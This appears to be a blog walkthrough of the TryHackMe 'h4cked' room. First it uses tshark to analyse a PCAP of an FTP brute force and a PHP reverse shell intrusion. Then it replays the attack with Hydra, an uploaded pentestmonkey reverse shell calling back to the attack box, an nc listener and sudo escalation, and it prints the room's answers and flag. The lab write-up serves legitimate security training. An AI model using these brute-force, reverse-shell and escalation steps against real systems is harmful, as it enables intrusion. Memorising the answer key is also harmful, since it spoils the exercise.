---
title: "TryHackMe h4cked: FTP PCAP Forensics to Reverse Shell Root"
date: 2026-12-28T15:25:00+05:30
lastmod: 2026-12-28T15:25:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-h4cked/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Wireshark
  - packet analysis
  - network forensics
  - FTP
  - Hydra
  - reverse shell
  - privilege escalation

draft: false
description: "TryHackMe h4cked walkthrough: read the FTP brute force and reverse shell in a PCAP with Wireshark, then replay the attack with Hydra and a web shell to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|h4cked |![h4cked room icon](https://cdn-images.tryhackme.com/room-icons/4754ca4214993b9701c7668bbca1a86a.png)|

**h4cked** is two rooms in one. Task 1 is a blue team exercise: you get a packet capture of a real intrusion and answer questions about what the attacker did. Task 2 flips it red: you deploy the same box and repeat the attack yourself to get the flag. It is an excellent bridge between defence and offence, and it reuses skills from the [Carnage Wireshark room](/post/thm-room-c2carnage/) on the forensics side and the [Password Cracking room](/post/thm-room-passwordcracking/) on the attack side.

The task capture is a 907 packet `.pcapng`. I read it with `tshark`, Wireshark's command line twin, because every answer is a `Follow TCP Stream` away and the terminal keeps the evidence tidy. Task 2 runs entirely from the TryHackMe AttackBox against the deployed target.

## Task 1: Oh no! We've been hacked!

The capture shows one attacker at `192.168.0.147` and one victim at `192.168.0.115`. Open it and look at the protocol hierarchy: almost everything is FTP on port 21, plus one long conversation where the victim connects out to the attacker on port 80. That port 80 conversation is the reverse shell calling home.

**The attacker is trying to log into a specific service.** Dozens of short FTP connections to port 21, each trying one password, is a brute force. The service is **FTP**.

**The tool by Van Hauser used to brute force services** is **hydra** (THC Hydra). The password list marching through `12345`, `password`, `12345678`, `123456789` in rockyou order is its signature.

**The username the attacker logs on with** is **jenny**. Every `USER` command in the capture carries the same name:

```bash
  # every FTP login attempt uses the same username
tshark -r Capture.pcapng -Y 'ftp.request.command=="USER"' -T fields -e ftp.request.arg | sort -u
  # jenny
```

**The user's password** is **password123**. Follow the one control stream that ends in `230 Login successful` and read the `PASS` that came just before it:

```bash
  # find the stream that logged in, then read its winning PASS
S=$(tshark -r Capture.pcapng -Y 'ftp.response.code==230' -T fields -e tcp.stream | head -1)
tshark -r Capture.pcapng -Y "tcp.stream==$S && ftp" -T fields -e ftp.request.command -e ftp.request.arg -e ftp.response.code
  # PASS password123  ->  230 Login successful.
```

![tshark reconstruction of the FTP attack showing the hydra brute force, the jenny password123 login, the working directory and the uploaded backdoor](/img/thm-h4cked/01-ftp-analysis.png)

**The current FTP working directory after login** comes from the `257` response to `PWD`: `"/var/www/html" is the current directory`, so the answer is **/var/www/html**. That it is the web root matters, because anything uploaded there is reachable over HTTP.

**The uploaded backdoor's filename** is **shell.php**, from the `STOR shell.php` command. The attacker then runs `SITE CHMOD 777 shell.php` to make sure it executes.

**The backdoor can be downloaded from a URL inside the uploaded file.** The two `ftp-data` packets carry the PHP source. Follow that stream and the header comment names its origin: **http://pentestmonkey.net/tools/php-reverse-shell**. This is the classic pentestmonkey PHP reverse shell.

With the shell uploaded, the attacker requests it over HTTP and catches the callback. The rest of Task 1 reads straight out of that port 80 stream.

```bash
  # follow the reverse shell session (victim :53734 -> attacker :80)
S=$(tshark -r Capture.pcapng -Y 'tcp.port==80 && tcp.port==53734' -T fields -e tcp.stream | head -1)
tshark -r Capture.pcapng -q -z follow,tcp,ascii,$S
```

![tshark follow of the reverse shell stream showing the hostname wir3, whoami as www-data, the python TTY upgrade, su to jenny, sudo su to root and the Reptile git clone](/img/thm-h4cked/02-reverse-shell.png)

**The command the attacker manually executed after getting a reverse shell** is **whoami** (the shell answers `www-data`).

**The computer's hostname** is **wir3**, both from the `uname -a` banner (`Linux wir3 ...`) and from the `www-data@wir3` prompt.

**The command used to spawn a new TTY shell** is the standard Python upgrade, **python3 -c 'import pty; pty.spawn("/bin/bash")'**. A raw reverse shell has no job control, so this is the first thing most attackers do.

**The command executed to gain a root shell** is **sudo su**. The attacker becomes `jenny` first, and because jenny may run any command with sudo, `sudo su` drops straight to `root@wir3`.

{{< ad >}}

**The attacker downloaded something from GitHub.** After getting root they run `git clone https://github.com/f0rb1dd3n/Reptile.git`, so the project name is **Reptile**.

**The project installs a stealthy backdoor and is known as a** **rootkit**. Reptile is a loadable kernel module rootkit: it hides files, processes and connections from the running kernel, which is how an attacker keeps root access after the first hole is patched.

## Task 2: Hack your way back into the machine

Now deploy the machine and walk the same path. Everything here runs from the AttackBox against the target. The attacker changed jenny's password after the capture was taken, so the first job is to find the new one.

**Run Hydra on the FTP service.** jenny's password is still weak enough to live in rockyou, so point Hydra at port 21 with that list:

```bash
  # -f stops at the first valid pair, -t 4 keeps the little lab box happy
hydra -l jenny -P /usr/share/wordlists/rockyou.txt -f -t 4 ftp://TARGET_IP
  # [21][ftp] host: TARGET_IP   login: jenny   password: [redacted]
```

![Hydra cracking the FTP password for jenny against the target, with the recovered password redacted](/img/thm-h4cked/03-hydra-crack.png)

Hydra finds it near the top of the list (line 82 of rockyou). I am redacting the value here because it is a live looted credential, but it is a nine digit number you will recognise the moment Hydra prints it.

**Change the values inside the web shell and upload it.** Take the same pentestmonkey `php-reverse-shell.php`, set `$ip` to your AttackBox address and `$port` to a listener port, then push it into the web root over FTP with jenny's new password:

```bash
  # set the callback address inside the shell
sed -i "s/127.0.0.1/ATTACKBOX_IP/; s/1234/4444/" php-reverse-shell.php
  # jenny's FTP home is /var/www/html, so this lands in the web root
curl -T php-reverse-shell.php ftp://TARGET_IP/shell.php --user 'jenny:[redacted]'
```

**Create a listener and execute the web shell.** Start `nc` on the port you set, then request the uploaded file so PHP runs it:

```bash
  # terminal 1: catch the shell
nc -lvnp 4444
  # terminal 2: trigger it
curl http://TARGET_IP/shell.php
```

The listener catches a shell as `www-data`. Upgrade it to a proper TTY, switch to jenny with the password Hydra found, then take root exactly as the original attacker did:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
su jenny          # password is the one Hydra recovered
sudo su           # jenny can sudo anything, so this returns root
```

**Become root, then read the flag** inside the Reptile directory that the attacker left in `/root`:

```bash
cat /root/Reptile/flag.txt
```

![Reverse shell escalated to root on the target, reading flag.txt from the Reptile directory](/img/thm-h4cked/04-root-flag.png)

The flag is **ebcefd66ca4b559d17b440b6e67fd0fd**, and the room is complete.

## Two things worth keeping

**FTP in a capture is plaintext, so the whole break in is readable.** Usernames, passwords, the `STOR` of the backdoor and the reverse shell session are all right there in the clear. When you triage a PCAP, chase the protocol that carries credentials first (FTP, HTTP, Telnet), follow the stream that returns a success code, and the attacker's own keystrokes tell you the rest. A single `230 Login successful` pinned the exact moment of compromise here.

**A changed password is not a fix when the password is still weak.** The defender reset jenny's FTP password after the incident, but it was still a rockyou entry, so Hydra walked back in within seconds. The same reused password then carried from FTP to the local account to full `sudo` root. Rotate credentials after a breach, yes, but rotate them to something a wordlist will never hold, and do not let one password unlock every layer.

Room solved 100%: 2 tasks, 20 answers.
